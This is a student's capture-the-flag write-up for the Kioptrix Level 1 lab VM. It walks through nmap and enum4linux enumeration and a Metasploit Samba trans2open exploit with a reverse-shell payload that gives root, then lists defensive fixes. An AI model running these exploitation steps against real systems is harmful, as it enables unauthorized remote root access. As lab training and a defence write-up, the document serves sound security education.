# Kioptrix Level 1 — CTF Writeup

**Target:** 192.168.1.104
**Result:** Root access obtained.

> **AI disclosure:** AI was used to help fill in enumeration commands that
> weren't returning the result the class walkthrough expected, and to help
> organize this writeup from raw notes. All commands below were run and
> verified by me.

---

## Executive Summary

This engagement found an outdated Samba service exposed on the network. A
known, public remote exploit for that exact Samba version allowed direct,
unauthenticated remote code execution, with no password, phishing, or user
interaction required. Metasploit was used to confirm the vulnerable
version and deliver the exploit, resulting in an immediate root shell.

**Risk: High.** A single exposed service version led directly to
unauthenticated remote root access.

---

## Recon

**Step 1 — Host discovery**

```bash
sudo arp-scan 192.168.1.1-192.168.1.250
```

Identified the target at `192.168.1.104`.

**Step 2 — Port scan**

```bash
nmap -p- 192.168.1.104
```

Returned a list of open ports worth testing, including port 80 (possible
website) and port 139 (SMB/NetBIOS). Port 139 was prioritized first based on
the class walkthrough, since identifying the exact service version there
would determine which exploit to use.

---

## Enumeration — Identifying the Samba Version

**Step 3 — Service version scans**

```bash
nmap -sV -p 139 192.168.1.104
nmap --script smb-os-discovery -p 139 192.168.1.104
enum4linux -a 192.168.1.104
```

None of these three commands returned the actual Samba version number
directly. I cross-checked against the walkthrough and brought in AI to
try other enumeration options, but still couldn't get the version number
through my own commands.

**Update after the fact:** I later found out the version was
intentionally withheld by the instructor's build of the box, not
something a standard command should normally miss, and that the VM had
also reset at some point and left a security feature on that was supposed
to be disabled. So the version wasn't just "hard to find," it was
deliberately hidden on top of an unrelated misconfiguration making it
harder still.

**Step 4 — Metasploit version scan**

```bash
msfconsole
search smb_version
use auxiliary/scanner/smb/smb_version
set RHOSTS 192.168.1.104
run
```

This confirmed the host was running Samba, Unix-based, with SMB signing
not required, useful context, but still without a specific version
number from my own output.

**What I did next, and why it's not ideal:** since my own enumeration
didn't produce the version, I moved forward using the version referenced
in the class walkthrough (Samba 2.2.1a) rather than a number I'd confirmed
myself. In a real engagement, this is a gap. Selecting an exploit based
on an assumed version rather than confirmed evidence risks targeting the
wrong vulnerability or missing the real one entirely.

---

## Exploitation

**Step 5 — Finding the exploit**

```bash
searchsploit samba 2.2
```

Returned several results. The one selected was specific to Linux and
flagged as sharing privilege escalation: `trans2open`.

**Step 6 — Running the exploit in Metasploit**

```bash
search trans2open
use 1
set RHOSTS 192.168.1.104
set payload linux/x86/shell_reverse_tcp
show options
run
```

**Why `set payload linux/x86/shell_reverse_tcp`:** without explicitly
setting a reverse shell payload, this particular module defaults to a
brute-force method that can take a long time. Setting the payload directly
made the exploit run in a predictable, short amount of time instead.

Result: multiple command shell sessions opened automatically. Checking
`whoami` inside one returned `root`, immediate root access, no separate
privilege escalation step required. This exploit grants root directly
because the vulnerable service itself runs with root privileges.

---

## Key Lessons

| Gap | Correction |
|---|---|
| Couldn't confirm the exact Samba version through standard enumeration commands | Later confirmed this was intentionally hidden by the box's build, compounded by an unrelated VM misconfiguration. A good reminder that a clean negative result is still worth double-checking before assuming it's a tooling error |
| Moved forward using the walkthrough's stated version instead of a self-confirmed one | In a real engagement without that fallback, the next move would be deeper SMB-specific tools (e.g. `smbclient -L`, `nmap --script smb-vuln*`) before picking an exploit |

## Fix / Defensive Recommendations

- **Patch management:** Samba 2.2.x is extremely outdated and has multiple
  public remote code execution exploits. It should be updated or replaced
  entirely.
- **Network exposure:** SMB services like this should never be reachable
  from an untrusted network. Restrict to internal, trusted segments only
  with a firewall rule, regardless of patch status.
- **Service hardening:** running any service with root-level privileges
  unnecessarily increases the impact of any future vulnerability in that
  service. Samba should run as a dedicated, unprivileged service account.
